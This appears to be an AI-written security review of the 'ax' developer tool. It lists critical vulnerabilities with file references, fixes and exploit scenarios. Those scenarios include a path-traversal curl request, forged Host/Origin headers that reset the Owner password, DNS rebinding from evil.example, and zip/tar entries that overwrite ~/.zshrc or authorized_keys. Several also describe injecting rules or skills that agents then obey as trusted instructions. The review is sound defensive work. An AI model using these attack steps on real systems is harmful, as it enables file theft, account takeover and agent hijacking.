# Full source review of ax

Review of the whole repository at commit `90b244c9` (ax 10.1.2), done on 26 and 27 November 2026. No code was changed. Pick the findings you want fixed; each fix then follows the old-coder workflow in its own pull request.

## Summary

- **About 335,000 lines read**: 37 Rust crates, the Command Center and ax-admin interfaces, installers, scripts, CI workflows, the site and the telemetry worker. They were split into 33 chunks of about 12,000 lines, each read in full by its own reviewer, plus one reviewer who followed security flows across crates.
- **788 findings after merging duplicates**: 21 critical, 360 important, 407 minor.
- **Every critical and important finding was checked by a second agent** that tried to disprove it against the code. It confirmed 368, rated 13 plausible and refuted 2. The minor findings were not checked.
- **I checked five critical findings myself, from five different areas, and all five hold.** The path traversal in the Command Center (C00) I reproduced live: your running `ax web` returned the repository's `Cargo.toml` from outside its web folder to a request with no credentials.
- A refutation rate of 2 in about 470 is low, so treat this as a strong list, not proof. Each finding names the file and line to check before fixing.

## Top ten improvements

| # | Improvement | Findings | Effort |
|---|---|---|---|
| 1 | **Lock down the Command Center HTTP server.** Fix the path traversal in the static file handler, check the Host header (DNS rebinding), stop deriving "local owner" from headers a client controls, and put the SonarQube proxy, Microsoft sign-in routes and skill catalog behind the same guard and read-only mode as the rest. With a non-loopback bind and no login, anyone on the network gets an agent terminal. | C00–C06, C20 | M–L |
| 2 | **Stop policy files from writing anywhere.** An absolute `source:` in a rule's frontmatter is accepted as-is, so importing a rule, or saving one over remote MCP with write access, can write any file the user can write. Confine `source:` to the project and the policy roots. | C09, C11 | S |
| 3 | **Make archive extraction safe.** Policy zip restore accepts entries like `//etc/...`, and skill `.tar.gz` extraction accepts absolute paths. Reject absolute paths and `..` after normalising, and cap decompressed size. | C08, C10 | S |
| 4 | **Don't destroy user data.** `install.sh --uninstall` deletes all of `~/.ax`, including `global.db`, company policy and memories. The installer replaces an IDE config it can't parse (JSONC with comments) with `{}` and writes it back. IDE seeding overwrites an existing `.clinerules`. `ax agent profile remove` accepts an empty id and can `remove_dir_all` the wrong directory. | C19, C17, C07, C16 | S each |
| 5 | **Keep source code from leaving without consent.** Offload switches itself on and sends code to a third-party model whenever a provider API key happens to be in the environment. Make it opt-in. | C13 | S |
| 6 | **Don't run untrusted code from cloned repositories.** Indexing a repository runs plugins from its `.ax/plugins` with no trust prompt. Treat them like Git hooks: off until the user trusts the folder. | C18 | M |
| 7 | **Bound `ax_guard`.** It reads any path on the host, with no size limit, before any check. Restrict it to the project and cap the read. | C12 | S |
| 8 | **Stop the indexer from panicking on ordinary source.** Unbalanced parentheses in an Express route and non-ASCII text near a React pattern crash the framework resolvers. This is one case of a wider pattern: byte-offset string slicing in about 20 places. | C14, C15, pattern 1 | M |
| 9 | **Don't print secrets.** `ax cursor auth show --json` prints the saved Cursor access and refresh tokens. Several other findings put keys in logs or error text. | security findings in cli-1, platform | S |
| 10 | **Update vulnerable dependencies.** `url` 2.5.8 (stack overflow, RUSTSEC-2026-0592) and `wasmtime` 36.0.20 (three advisories) have fixed versions. `astro` on the site has a moderate advisory with a fix. | tool results | S |

## Patterns that recur across the code

These came up independently in many chunks. Fixing them as patterns, with a shared helper and a lint or test, is worth more than fixing each instance.

1. **Byte-offset slicing of text** (`&s[..n]`, `s[i..j]` on user, source or remote text) panics on multi-byte characters. Reported in at least 6 chunks, including the indexer, prompt hook, pricing and savings. Use one char-boundary-safe truncation helper.
2. **Errors swallowed into success** (`.ok()`, `let _ =`, `unwrap_or_default()`, `unwrap_or(true)`) in setup, hooks and sync paths, so a failed step reports success. Reported in about 14 places across chunks.
3. **Shared files updated without locking or atomic replace**: read-guard state, `~/.cursor/hooks.json`, turn files, IDE configs. Hooks run as separate, often parallel processes, so updates get lost.
4. **Path handling without containment**: absolute paths and `..` accepted from frontmatter, archives, requests and tool arguments. One `contained_join(root, rel)` helper used everywhere would close a whole class (patterns behind C00, C08–C12).
5. **Unbounded growth**: replication snapshots, audit rows, logs and caches with caps but no compaction, and archive or request bodies read without a size limit.
6. **Large files with few tests**: `ax-cli/src/main.rs` (4,103 lines), `ax-mcp/src/tools.rs` (3,974), `ax-usage/src/spec_hierarchy.rs` (3,683). Several command files have one test or none.
7. **Duplicated logic**: project-root discovery, JSON output helpers, git output parsing and DB pool setup exist in several copies that have drifted apart.

## Tool results

| Check | Result |
|---|---|
| `cargo audit` | 4 vulnerabilities: `url` 2.5.8 (RUSTSEC-2026-0592), `wasmtime` 36.0.20 (RUSTSEC-2026-0566, -0569, -0571). 9 unmaintained crates, including `chrono`, `chrono-tz`, `fxhash`, `paste` and `unsafe-libyaml`. |
| `npm audit` | Command Center UI and ax-admin UI: clean. Site: one moderate advisory in `astro`, fix available. |
| `cargo fmt --check` | 200 differences, mostly in `ax-admin` (116), `ax-mcp` (34) and `ax-neural` (32). CI does not check formatting. |
| `cargo clippy` | Not run locally during the review. CI runs it with `-D warnings`, and it passed on this commit. |
| Size | 10 source files over 1,900 lines. `ax-utils` is used by 29 crates; `ax-cli` depends on 28 workspace crates. |
| Known flaky tests | `ax-web` `b16_delete_rule` and `ax-memory` `r2_nothing_related_gives_no_block` each failed once in CI during the v10.1.2 release. Two `ax-mcp` tests fail locally (`unchanged_catalog_and_memory_titles_are_sent_once_per_session`, `preflight_returns_exact_indexed_manifest_line`). |

## Coverage and limits

- Every file on every chunk list was read to the end, with these exceptions:
  - `crates/ax-web/web-ui/src/index.css` (17,103 lines) was reviewed for structure, not line by line.
  - The built CSS in `web-ui/dist` and two committed `.pyc` files were not reviewed; the `.pyc` files are reported as a finding.
- The cross-cutting security reviewer could not trace everything:
  - plugin download and extraction;
  - ax-admin's MCP client and secret store, beyond its guard and router;
  - process spawning in the LSP and hook code;
  - every quoting call in replication;
  - the telemetry worker beyond a skim;
  - the policy export and Microsoft sign-in router.
  The per-crate reviewers did read all of those files.
- Each reviewer kept at most 25 findings. Lower-value ones they dropped are listed in their notes, which are kept with the raw data.
- Minor findings were not verified.
- The first run hit a model usage limit. It was resumed on another model, which wrote 7 of the reviews and nearly all verifications.

## How to read the findings

Each finding has an id, a severity, a verdict (CONFIRMED, PLAUSIBLE, or UNVERIFIED for minor findings), the file and line, the problem, a concrete failing scenario, a proposed fix and an effort (S = under an hour, M = up to a day, L = more). Critical findings come first, then important findings per subsystem, then minor findings per subsystem in short form.


## Critical findings

### C00. Path traversal in the SPA fallback: any file readable without authentication

`crates/ax-web/src/lib.rs:717` · critical · security · effort S · **CONFIRMED**

- **Problem:** handle_spa takes uri.path(), strips the leading '/', and dist_file() does `root.join(path)` + `std::fs::read` for every dist root (AX_WEB_DIST, the compile-time CARGO_MANIFEST_DIR/web-ui/dist, and <exe>/../../../crates/ax-web/web-ui/dist). `..` segments are never rejected and the result is never checked to stay inside the root. The fallback is outside the web_auth gate (non-/api paths pass) and share_token_middleware lets every path starting with `/assets/` through without a token.
- **Scenario:** Verified against the running server on this machine: `curl --path-as-is http://127.0.0.1:7070/assets/../../../Cargo.toml` returned 200, text/x-toml, 2225 bytes (crates/ax-web/Cargo.toml). With more `..` segments any file the process can read is served (~/.ssh keys, ~/.ax/global.db, .env). It works whenever a dist root exists on disk (every dev checkout, any AX_WEB_DIST install) and on Windows even when the baked path does not exist, because Win32 resolves `..` lexically. With `ax share` (0.0.0.0) the `/assets/` prefix bypasses the share token, so any LAN peer can do it.
- **Fix:** In dist_file reject any path that contains a `..`, `.` or empty component, a backslash, or is absolute (or canonicalize the candidate and require starts_with(canonical root)). Serve only from the embedded WEB_DIST in release builds and keep the disk-first lookup behind a debug/dev flag. Add a test that requests `/assets/../../Cargo.toml` and expects 404.
- **Verifier:** dist_file (lib.rs:714-725) does root.join(path) + std::fs::read with no '..' rejection or containment check; handle_spa (746) passes uri.path() trimmed of '/'. nest_routers (workspace_state.rs:131-205) adds no path normalization; web_auth::gate (web_auth.rs:1327) lets every non-/api, non-vault path through, and enforce_share_token (share_auth.rs:72) lets every '/assets/' path through without a token. Re-checked against the running server: `curl --path-as-is http://127.0.0.1:7070/assets/../../../Cargo.toml` returned 200 text/x-toml 2225 bytes. crates/ax-web/web-ui/dist/assets exists in this checkout.

### C01. "Local owner" check is built only from client-controlled headers; remote callers become Owner

`crates/ax-web/src/local_owner.rs:32` · critical · security · effort M · **CONFIRMED** (also reported in security)

- **Problem:** browser_serves() decides that a request comes from the local owner's browser using Host, Origin, Sec-Fetch-Site and X-Forwarded-Proto only. For a non-loopback Host with no Origin it returns true when `x-forwarded-proto: https` is present; for a loopback Host with no Origin it returns true outright. access_api::authorize (access_api.rs:106) uses this as the whole authentication when web login is not enabled, then acts as the first active Owner. The CSRF token it also requires is a process-wide static that `GET /api/access/session` hands to anyone who passes the same check.
- **Scenario:** Command Center started with `--bind 0.0.0.0` (or behind a reverse proxy / tunnel) and web login not yet enabled, which is the default. A remote client sends `GET /api/access/session` with `Host: 127.0.0.1:7070` (or any host plus `X-Forwarded-Proto: https`) and no Origin, receives the CSRF token, then `POST /api/access/clients` and `/clients/{id}/token` with `x-ax-access-csrf`. It now holds an owner-scoped client credential, can list members and credentials, revoke nodes, and add itself as Owner.
- **Fix:** Base the local-owner decision on the peer socket address (ConnectInfo<SocketAddr> is already installed in serve_with): require a loopback peer and no X-Forwarded-For/Forwarded header for the unauthenticated owner path; treat every proxied or non-loopback request as requiring a signed-in session or client credential. Bind the CSRF token to a session cookie instead of a global static. Add tests with a non-loopback peer and spoofed headers.
- **Verifier:** browser_serves (local_owner.rs:8-41) reads only the Host, Origin, Sec-Fetch-Site and X-Forwarded-Proto headers. A loopback Host with no Origin returns true. Any other Host with no Origin returns true when x-forwarded-proto is https, and a matching Origin also passes via origin_names_host. When web login is off, access_api::authorize (105-131) relies on this check alone and then acts as the first active Owner. The /session route (554, registered at 797 behind the same authorize layer) returns the process-wide CSRF token on a GET. Reaching it needs a non-loopback, writable server: `ax desktop --bind 0.0.0.0`, or `ax web` behind a tunnel or reverse proxy. A tunnel such as cloudflared adds X-Forwarded-Proto https and the real Host, so every remote client passes. `ax share` is read-only, so mutations are blocked there (line 28).

### C02. No Host-header allowlist: DNS rebinding reaches every unguarded API, including the agent

`crates/ax-web/src/lib.rs:871` · critical · security · effort M · **CONFIRMED**

- **Problem:** The app assembled by nest_routers has CORS and (opt-in) login, but nothing validates the Host header. CORS does not protect against DNS rebinding because the attacker page becomes same-origin with the server. Only the PTY websocket, the mount/installer/folder routes and access_api check Host or Origin themselves; everything else (source, memories, policy, DAV pages, agent config, agent chat) accepts any Host.
- **Scenario:** The user has `ax web` on the default 127.0.0.1:7070 and visits a page on evil.example:7070 whose DNS is rebound to 127.0.0.1. The page's same-origin fetches read `/api/source?path=...` and `/api/memory`, PUT rules and skills through `/dav/rules/x.md` (policy injection into every agent turn), and POST `/api/agent/chat/stream` with its own prompt, which runs the configured external agent CLI in the project directory (agent.rs:454-531).
- **Fix:** Add one outermost middleware that rejects requests whose Host is not an expected authority: loopback names with the server port, the explicit bind address, and a configured public hostname when a proxy is used. Apply it to /api, /dav, /ax and websocket routes alike, and add a test with `Host: evil.example:7070`.
- **Verifier:** No layer in nest_routers checks the Host header. command_center_cors only controls cross-origin response reads, so it does not stop DNS rebinding, where the attacker page is same-origin. The web_auth gate passes everything while login is not enabled (web_auth.rs:1350). handle_chat_stream (agent.rs:454-531) checks neither Host, Origin nor readonly before calling run_external_prompt or run_builtin_turn. DAV refuse() (dav/mod.rs:96-126) only applies mount::allowed to folders/ paths, so a PUT to a rules page is accepted from any Host. Only the PTY websocket (reject_untrusted_origin), the mount, folder and installer routes and access_api check Host or Origin.

### C03. SonarQube proxy gives every caller admin rights, with no read-only, Origin or CSRF check

`crates/ax-web/src/sonar_proxy.rs:386` · critical · security · effort M · **CONFIRMED**

- **Problem:** handle_sonar_ui_proxy is mounted with routing::any and forwards every method to SonarQube with the configured admin Basic credentials (send_upstream, line 581). It never checks hub.readonly, the caller's role, Origin or sec-fetch-site. should_skip_request_header (line 623) also strips Origin and Referer before forwarding. No global write guard exists in ax-web; read-only is enforced per handler only.
- **Scenario:** 1) `ax share` sets readonly=true, but a share-token viewer can POST /api/ship/sonar/ui/api/users/change_password or /api/user_tokens/generate and it runs as the Sonar admin. 2) In local mode with web login off, any website the owner visits can submit a form POST (a simple request, no preflight) to http://127.0.0.1:<port>/api/ship/sonar/ui/api/... and it executes as admin; because Origin is stripped, SonarQube cannot detect it either.
- **Fix:** Refuse non-GET/HEAD methods when hub.readonly. For mutating methods require a same-origin check (local_owner::browser_serves) or the existing x-ax-csrf token. Consider a read-only Sonar user for the proxy instead of the admin account.
- **Verifier:** ship.rs:73-82 mounts handle_sonar_ui_proxy with routing::any. The handler never checks hub.readonly, and the auth header comes from SonarProxyCache::ensure, which uses basic_auth(admin_user, admin_password) (sonar_proxy.rs:345). should_skip_request_header strips origin and referer (around line 623). lib.rs:851 sets readonly=true for share sessions, but share_token_middleware only checks the token, not the method, so a share viewer can send any method through as the Sonar admin. web_auth::gate runs its Origin check only when login is active (line 1350 returns early otherwise), and command_center_cors does not block simple form POSTs, so the cross-site POST in local mode also holds.

### C04. Microsoft auth endpoints are exempt from the share token and have no guard of their own

`crates/ax-web/src/share_auth.rs:77` · critical · security · effort S · **CONFIRMED**

- **Problem:** enforce_share_token lets every path starting with /api/auth/microsoft through without a token. The handlers behind it (policy_share.rs:151-207: ms_device_start, ms_device_poll, ms_auth_status, ms_set_config, ms_sign_out) have no state, no readonly check and no local-owner check. web_auth::gate also passes when web login is not enabled.
- **Scenario:** During an `ax share` session exposed on the LAN or a tunnel, an unauthenticated client sends DELETE /api/auth/microsoft and the owner's Microsoft tokens are cleared. PUT /api/auth/microsoft/config rewrites the client id in the user's config and in the process environment. GET /status returns the signed-in account status without a token.
- **Fix:** Remove the exemption (the device flow is started from the authenticated UI). Add hub.readonly and local_owner::browser_serves checks to the mutating Microsoft handlers.
- **Verifier:** share_auth.rs:77 lets every path starting with /api/auth/microsoft through without the share token. web_auth::excluded (web_auth.rs:1302) also exempts /api/auth/ even when login is on. microsoft_auth_router (policy_share.rs:44-48) exposes DELETE / (ms_sign_out clears the tokens), PUT /config (writes the client id to the config file and sets AX_MS_CLIENT_ID) and GET /status. None of these handlers has a state, readonly or local-owner check.

### C05. Skill catalog install, publish, settings and audit routes ignore read-only mode

`crates/ax-web/src/skill_catalog_api.rs:116` · critical · security · effort S · **CONFIRMED**

- **Problem:** None of the handlers in this file check hub.readonly, although they are merged into the policy router whose own handlers all do. install (116) fetches a remote source and writes skills into the project's agents directory. put_settings (91) stores an arbitrary publish_remote. publish_one (275) clones that remote and pushes, or copies into any local directory after remove_dir_all of <dir>/skills/<name> (publish.rs:16). publish_remote is passed to `git clone` without a `--` separator (remote.rs:147).
- **Scenario:** A share-token viewer (read-only session) POSTs /api/policy/skills/catalog/install with an attacker repository. The skill lands in .agents/skills and is loaded by the owner's agents as trusted instructions. The same viewer can PUT settings with publishRemote set to a local directory or to an option-like string and then call /skills/<name>/publish.
- **Fix:** Return 403 when hub.readonly on install, put_settings, publish_one, audit_one, audit_rule_one and audit_candidate. Validate publish_remote (https/ssh URL, or a path under the project) and pass `--` before the URL in git_clone.
- **Verifier:** skill_catalog_api.rs never mentions readonly. install (116), put_settings (91), publish_one (275) and the audit POSTs write without a guard. policy.rs:113 merges these routes, and the only layer is DefaultBodyLimit. publish_blocking (line 450) treats a publish_remote that is a directory as a local target, and stage_one_skill calls remove_dir_all on <dir>/skills/<name>. Otherwise it calls git_clone, which runs `git clone --depth 1 <url> <dest>` with no `--` separator (remote.rs). In a share session (readonly) none of this is blocked, apart from the bearer-scope path for axc_ tokens.

### C06. Anyone reaching ax through a same-host reverse proxy is treated as the Owner without a session

`crates/ax-web/src/web_auth.rs:102` · critical · security · effort M · **CONFIRMED**

- **Problem:** password_owner_without_session returns true for `local_only && proxied`. proxied_browser() is true for any request whose TCP peer is loopback, whose Host is not a loopback name, and whose Origin names that Host (local_owner::browser_serves). Behind a reverse proxy or tunnel on the same machine (the Cloudflare case named in local_owner.rs) every internet visitor has a loopback peer and controls Host/Origin, so browser_member() (line 206) returns the Owner id for an unauthenticated request. X-Forwarded-For is not consulted on this path. The /api/web-auth/users/, /sessions, /passkeys, /config and /setup paths are excluded from the gate, so nothing else stands in front. The unit test at line 1561 asserts this behaviour with a remote X-Forwarded-For.
- **Scenario:** ax web bound to 127.0.0.1 behind cloudflared/nginx at https://admin.example, login enabled. Attacker sends `POST /api/web-auth/users/local-owner/password` with `Host: admin.example`, `Origin: https://admin.example`, body {"password":"attacker-pass-123"}. browser_member returns the Owner, require_owner passes, the recent-login check is skipped because there is no session (line 688), `trusted` is true via proxied_browser. The Owner password is replaced (the Owner id is the constant "local-owner" from access_api.rs:166) and the attacker logs in as Owner. With login not yet enabled the same visitor can call /setup then /config {enabled:true} and lock the real owner out; with login enabled `POST /config {enabled:true}` revokes every session.
- **Fix:** Never grant Owner identity without a session on the proxied path. Restrict the session-less bootstrap to a true loopback request (loopback peer, loopback Host, no forwarding headers), or require a one-time setup token printed on the local console. Once login is enabled, require a valid recent session for user_password, configure and all other management routes regardless of where the request comes from. Update the test at line 1561 to assert the refusal.
- **Verifier:** proxied_browser (web_auth.rs:84-90) only requires a loopback peer, a non-loopback Host, and browser_serves (local_owner.rs:8-41), which accepts any Origin that names the Host and never looks at X-Forwarded-For. password_owner_without_session (line 102) returns true for local_only && proxied, so browser_member (lines 206-218) hands back the active Owner id when there is no session. gate() lets /api/web-auth/users/, /setup and /config through untouched (lines 1293-1299, 1327). user_password skips the recent-login check when there is no session (line 688), and `trusted` is true through proxied_browser (line 695). The unit test at line 1561 asserts exactly this with a remote X-Forwarded-For. Any client sending forged Host/Origin through a same-host proxy or tunnel can therefore reset the Owner password, and configure() also accepts served_operator.

### C07. Seeding overwrites a user's existing .clinerules file

`crates/ax-policy/src/ide_seed.rs:569` · critical · correctness · effort S · **CONFIRMED**

- **Problem:** seed_cline_bootstrap treats any .clinerules that is not byte-equal to the template as stale. It keeps only the text before <!-- AX_START -->. When the file has no ax marker, custom_prefix is None and the whole file is replaced by CLINE_RULE_BODY. Text after <!-- AX_END --> is always dropped. If .clinerules is a directory (Cline supports a rules folder), read_to_string fails and the `?` aborts the whole IDE seed.
- **Scenario:** A project already has its own .clinerules with team rules and no ax block. The user runs ax init (seed_ide_agent_workflow). cline_bootstrap_stale returns true, content.find(AX_SECTION_START) is None, and the file is rewritten with only the ax template. The team rules are gone.
- **Fix:** Handle .clinerules like the other shared files: call replace_or_append_marked_section so only the marked block is replaced or appended and everything before and after it is kept. Skip (and record as skipped) when the path is a directory.
- **Verifier:** ide_seed.rs:562-578: for an existing .clinerules, cline_bootstrap_stale returns true whenever content.trim() != CLINE_RULE_BODY.trim(). That covers every user-owned file. Without AX_SECTION_START, custom_prefix is None and line 578 writes only CLINE_RULE_BODY. Nothing after the ax block is kept, and `force` is never checked on this path, although the doc comment on seed_ide_agent_workflow_with_force says that with force=false existing files are left alone. A .clinerules directory passes path.exists() at line 551, and read_to_string at 562 then fails with `?`, which aborts the seed of every IDE file. User data is lost, so critical is justified.

### C08. Policy zip restore writes outside .agents via a double-slash entry name

`crates/ax-policy/src/zip_package.rs:1058` · critical · security · effort S · **CONFIRMED**

- **Problem:** restore_policy_zip copies every zip member under `skills/<id>/` to `dest_root.join(rel)`, where `rel = &path[prefix.len()..]` is only checked for being empty or containing `..`. zip_entry_ok accepts any name that starts with `skills/` and has no `..`, so a member named `skills/x//abs/path` passes, yields rel = `/abs/path`, and `Path::join` with an absolute path discards dest_root. On Windows `skills/x/C:/...` does the same.
- **Scenario:** A shared .ax-policy.zip has a manifest with skill id `x`, a valid `skills/x/SKILL.md`, and a member `skills/x//Users/victim/.zshrc`. The preview shows one new skill; the default action for a new item is Overwrite, so `ax policy` restore or the web restore endpoint (ax-web policy.rs:1695) overwrites /Users/victim/.zshrc with attacker content.
- **Fix:** Reject, in zip_entry_ok and again before the write, any name with an empty, `.` or `..` segment, a leading `/`, a drive prefix or a `:`; build the destination from validated `Path::components()` (Normal only) and assert the joined path starts_with dest_root. Add a test next to zip_slip_and_bad_kind_rejected.
- **Verifier:** zip_entry_ok (zip_package.rs:465) only rejects '..', a leading '/' and './', so 'skills/x//Users/victim/.zshrc' passes read_zip_map. preview_skill (528) validates only meta.id and meta.path (SKILL.md), so the item is 'new', and default_restore_action (290) returns Overwrite for new items. restore then takes rel = path[prefix.len()..] = '/Users/victim/.zshrc' (1058), checks only for empty or '..', and dest_root.join(rel) at 1062 throws dest_root away because rel is absolute. std::fs::write then overwrites the target. A Windows drive-letter rel such as 'C:/...' has the same effect.

### C09. Frontmatter `source:` lets an imported rule or skill write and read any file

`crates/ax-policy/src/store.rs:198` · critical · security · effort M · **CONFIRMED**

- **Problem:** write_rule_files / write_skill_files (line 420) take `frontmatter.source`, resolve it with resolve_source_path (paths.rs:122) and write the serialized item there. resolve_source_path returns absolute paths unchanged and accepts any project-relative path without `..`; nothing confines the target to a policy directory. The same resolver is used by index.rs to load the body, so it is also an arbitrary read into agent context. Pack import applies items directly because require_review defaults to false (config.rs:102).
- **Scenario:** A teammate's (or a compromised) shared pack contains a rule with `source: .git/hooks/post-merge` or `source: /Users/dev/project/src/main.rs`. After git pull the import calls apply_rule -> save_rule -> write_rule_files and overwrites that file with the rule text; an existing executable hook keeps its mode and its body lines now run as shell. With `source: /Users/dev/.ssh/config` and a stub body, indexing reads the file into the rule body that preflight injects.
- **Fix:** Confine `source` to configured policy roots and the scope policy directories: canonicalize and require starts_with one of those roots, require the .mdc / SKILL.md file name, refuse symlinks. Strip or reject `source` on items that arrive through pack import, zip restore or pending approval unless it uses the `root:<id>/` form of a locally configured root.
- **Verifier:** write_rule_files (store.rs:198-220) takes frontmatter.source, resolves it with resolve_source_path and calls write_utf8 on the result. resolve_source_path (paths.rs:122-124) returns absolute paths unchanged, and relative paths only need to avoid '..'. Nothing limits the target to a policy directory. save_rule (127) does not validate source. Pack import passes the parsed frontmatter straight to apply_rule -> save_rule (pack.rs:339/408), and require_review defaults to false (config.rs:102), so a new rule from a pack is applied right away. std::fs::write keeps the existing file mode, so an executable hook stays executable. I did not trace the arbitrary-read half through index.rs, but the write half holds.

### C10. tar.gz extraction writes absolute paths outside the skill directory

`crates/ax-skill-catalog/src/wellknown.rs:165` · critical · security · effort S · **CONFIRMED** (also reported in security)

- **Problem:** extract_tar_gz only rejects entries containing a ParentDir component (lines 155-160). An entry whose path is absolute (for example /Users/me/.zshrc) passes the check, and `dest.join(path)` with an absolute path discards `dest`, so fs::write lands on the absolute path. The zip branch is safe because it uses enclosed_name(); the tar branch has no equivalent.
- **Scenario:** A well-known index lists a skill with "url": "https://host/pdf.tar.gz". The archive contains an entry named /Users/victim/.ssh/authorized_keys. `ax skill add` or even `ax skill audit --source` (audit_candidate materializes the candidate, and audit is the step meant to be safe before install) overwrites that file with attacker content.
- **Fix:** Reject any component that is not Component::Normal (RootDir, Prefix, ParentDir), or strip to Normal components and verify the joined target starts_with(dest). Also skip non-regular entry types explicitly. Add a test with an absolute and a `..` entry.
- **Verifier:** wellknown.rs:155-160 rejects only Component::ParentDir; RootDir/Prefix components pass. Line 165 does dest.join(path) with the raw entry.path() from the tar crate, which returns the header path without the sanitising that unpack_in applies. Path::join with an absolute path replaces dest, so fs::write at line 175 writes to the absolute path. The zip branch uses enclosed_name() (line 132) and is safe. Both audit paths reach this code with an attacker-chosen index and archive: ax-cli audit_candidate (skill_catalog.rs:585) and ax-web audit_source (skill_catalog_api.rs:421) call materialize_well_known. Writing into a tempdir gives no protection against an absolute target.

### C11. Remote policy save can write a file to any absolute path via frontmatter.source

`crates/ax-mcp/src/remote/server.rs:610` · critical · security · effort S · **CONFIRMED**

- **Problem:** The remote guard for ax_policy_capture action=save only rejects scope != project and rootId/root_id. It does not look at rule.frontmatter.source or storage. RuleFrontmatter has a `source` field; PolicyStore::save_rule -> write_rule_files (crates/ax-policy/src/store.rs:198-220) resolves it with resolve_source_path, which returns absolute paths unchanged (crates/ax-policy/src/paths.rs:122-125) and also accepts `root:<id>/...`, then create_dir_all + write_utf8 the serialized rule there.
- **Scenario:** A remote principal with the write grant (ax:write) calls ax_policy_capture {action:'save', rule:{frontmatter:{id:'x', level:'INFO', alwaysApply:true, storage:'files', source:'/home/svc/.ssh/authorized_keys'}, body:'ssh-ed25519 AAAA... attacker'}}. The server writes attacker-controlled text to that path (parent dirs created). `source:'root:shared/rules/x.mdc'` likewise writes into a policy root shared by every project, which the comment says must be impossible remotely.
- **Fix:** In the remote handler reject (or strip) `source`, `storage`, and any unknown frontmatter key for save; better, build the RuleFrontmatter server-side from an allow-list of fields (id, level, triggers, globs, alwaysApply, priority, description). Independently make resolve_source_path refuse absolute paths outside the project/policy roots. Add a remote test for source/storage.
- **Verifier:** The remote guard in server.rs:608-623 checks only frontmatter scope, rootId and root_id. request_context::validate and public_args do not strip `source` or `storage`. tools.rs:2005 deserializes RuleFrontmatter directly from the caller's JSON, and that type has `storage` and `source` fields (types.rs:164-168). save_rule -> effective_storage honors a per-item `storage:'files'` override (config.rs:39-46), so write_rule_files takes the source branch (store.rs:197-220). There resolve_source_path returns absolute paths unchanged (paths.rs:122-125) and accepts `root:<id>/...`. The code then runs create_dir_all on the parent and write_utf8 of the serialized rule to the target. So an ax:write principal can write a file anywhere the server user can write.

### C12. ax_guard reads any path on the host, unbounded, before any check

`crates/ax-mcp/src/tools.rs:2122` · critical · security · effort S · **CONFIRMED**

- **Problem:** guard() builds `ax.project_root().join(path_str)` from the caller's string and, when no content is passed, calls `std::fs::read(&path)` (lines 2123 and 2147). An absolute path replaces the root in join, and `..` is not rejected. The read is synchronous, unbounded and happens before guard_operation. ax_guard is in the remote CONTEXT_TOOLS list, so a read-only remote principal can reach it. diagnostics() does the same at line 2204.
- **Scenario:** Remote read-only client calls ax_guard {path:'/dev/zero'} (or a FIFO / multi-GB file): std::fs::read never returns or allocates until the shared server is OOM-killed, taking down every project. With {path:'/etc/shadow'} or '../../other-project/.env' the returned violations (built-in secrets/encoding rules) act as an oracle on files outside the project.
- **Fix:** Normalize and require the path to stay under project_root (reject absolute and `..`, canonicalize parent and compare prefix) before touching the file system; only read regular files, cap the size (e.g. 2 MB via metadata + take()), and do it with tokio::fs or spawn_blocking. Apply the same helper in diagnostics().
- **Verifier:** tools.rs:2122 builds the path as project_root().join(path_str). An absolute path replaces the root and `..` is not rejected. When no content is given, line 2123 calls std::fs::read before guard_operation, with no size bound. The read is synchronous and blocks inside the async handler. The multi-path branch (2146-2147) and diagnostics (2203-2204) do the same. ax_guard is in remote CONTEXT_TOOLS (server.rs:31), so a read-only principal can reach it. Reading /dev/zero or a FIFO grows memory without limit or blocks forever. The violations returned for a path outside the project act as an oracle on that file's content.

### C13. Offload turns itself on and sends source code to a third party when any provider API key is in the environment

`crates/ax-reasoning/src/config.rs:387` · critical · security · effort S · **CONFIRMED**

- **Problem:** resolve_offload() falls back to detect_provider() when no URL is configured: the mere presence of OPENAI_API_KEY, CEREBRAS_API_KEY, GROQ_API_KEY, TOGETHER_API_KEY, FIREWORKS_API_KEY or OPENROUTER_API_KEY sets enabled=true (origin "auto"). maybe_synthesize_explore is called on every MCP ax_explore (crates/ax-mcp/src/tools.rs:416) and CLI explore, so the query plus the retrieved source is POSTed to that provider. seed_offload_on_init (line 319) additionally persists such a provider as the active offload during `ax init` without asking. The docs (site/.../configuration.md line 176) say `url` is "required to enable offload".
- **Scenario:** A developer has CEREBRAS_API_KEY (or OPENAI_API_KEY) exported for an unrelated tool and never configured offload. They run ax_explore in a proprietary repo: the retrieved source and question are sent to api.cerebras.ai / api.openai.com with their key, and the agent receives a remote-model summary instead of the graph output. Nothing in the reply or logs says a remote call happened unless they run `ax offload status`.
- **Fix:** Make offload strictly opt-in: enable only when a URL is set in config or AX_OFFLOAD_URL. Keep detect_provider for `ax offload status`/init as a suggestion ("found OPENAI_API_KEY; run ax offload set-endpoint ... to enable"), and have seed_offload_on_init only write the catalog, not an active `offload` section, unless the user confirms. Add a test that resolve_offload().enabled is false with only a provider key set.
- **Verifier:** resolve_offload (config.rs:387-397) calls detect_provider() whenever neither AX_OFFLOAD_URL nor config url is set; any non-empty OPENAI/CEREBRAS/GROQ/TOGETHER/FIREWORKS/OPENROUTER key sets url, so enabled=url.is_some() is true with origin "auto". synthesize_offload (reasoner.rs:58-106) then POSTs the query plus the full explore context to {url}/chat/completions with that key as the Bearer token. It is reached unconditionally from MCP explore (ax-mcp/src/tools.rs:416) and CLI explore (ax-cli/src/commands/explore.rs:48,54). In --json mode the call happens and its result is discarded, which is still a send. seed_offload_on_init (config.rs:305-319) writes the first discovered provider as active offload during `ax init` without a prompt. The docs at site/.../configuration.md:176 say url is "required to enable offload", which contradicts this. The only opt-out is AX_OFFLOAD_DISABLE=1.

### C14. Unbalanced parentheses in a route call panic the indexer

`crates/ax-resolution/src/frameworks/express.rs:152` · critical · correctness · effort S · **CONFIRMED**

- **Problem:** match_delim returns usize::MAX when it never finds the closing delimiter. The guard `close_paren <= open_paren` is false for usize::MAX, so line 156 runs `safe[open_paren + 1..usize::MAX]`, which panics. extract_arrow_body at line 258-260 has the same pattern with `end > b`. match_delim also ignores regex literals and template `${}` nesting, so normal code can look unbalanced.
- **Scenario:** A JS file contains `app.get('/a', (req, res) => res.send(/\(/.source))`. The `\(` inside the regex literal is counted, depth never returns to 0, match_delim returns usize::MAX and the slice panics. A file that is half-typed when the watcher reindexes it does the same.
- **Fix:** Have match_delim return Option<usize> and `continue` on None. Use `if end == usize::MAX` guards in both call sites until then. Add a test with an unbalanced route call.
